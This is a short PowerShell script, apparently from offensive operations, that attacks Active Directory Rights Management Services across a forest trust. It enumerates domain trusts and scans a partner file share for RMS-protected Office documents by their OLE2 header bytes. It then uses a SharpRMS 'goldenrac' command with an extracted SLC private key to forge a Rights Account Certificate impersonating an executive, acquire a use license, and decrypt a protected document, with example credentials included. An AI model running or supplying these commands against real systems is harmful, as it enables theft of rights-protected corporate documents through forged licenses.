# Cross-forest AD RMS trust discovery and forged RAC license acquisition
$trusts = nltest /domain_trusts /all_trusts

# Sweep share for RMS-protected Office documents (OLE2 D0-CF-11-E0 + DRMEncryptedTransform)
Get-ChildItem -Path "\\filesrv.partner.local\shares" -Filter "*.docx" -Recurse | ForEach-Object {
    $bytes = [System.IO.File]::ReadAllBytes($_.FullName)[0..3]
    if (($bytes[0] -eq 0xD0) -and ($bytes[1] -eq 0xCF) -and ($bytes[2] -eq 0x11) -and ($bytes[3] -eq 0xE0)) {
        Write-Output "Protected OLE container: $($_.FullName)"
    }
}

# Forge RAC with extracted SLC private key and acquire use license from trusting forest
.\SharpRMS.exe goldenrac /keyfile:slc.bin /template:forged_rac.xml /infile:SECRET_PLAN.docx /server:http://rms.partner.local /user:CORP\lowpriv.user /password:Spring2026! /target:exec.owner@partner.local /sid:S-1-5-21-1000000001-2000000002-3000000003-1105
.\SharpRMS.exe decrypt /keyfile:forged_rac_priv.bin /infile:SECRET_PLAN.docx /uselicense:use_license.xml /outfile:recovered.docx
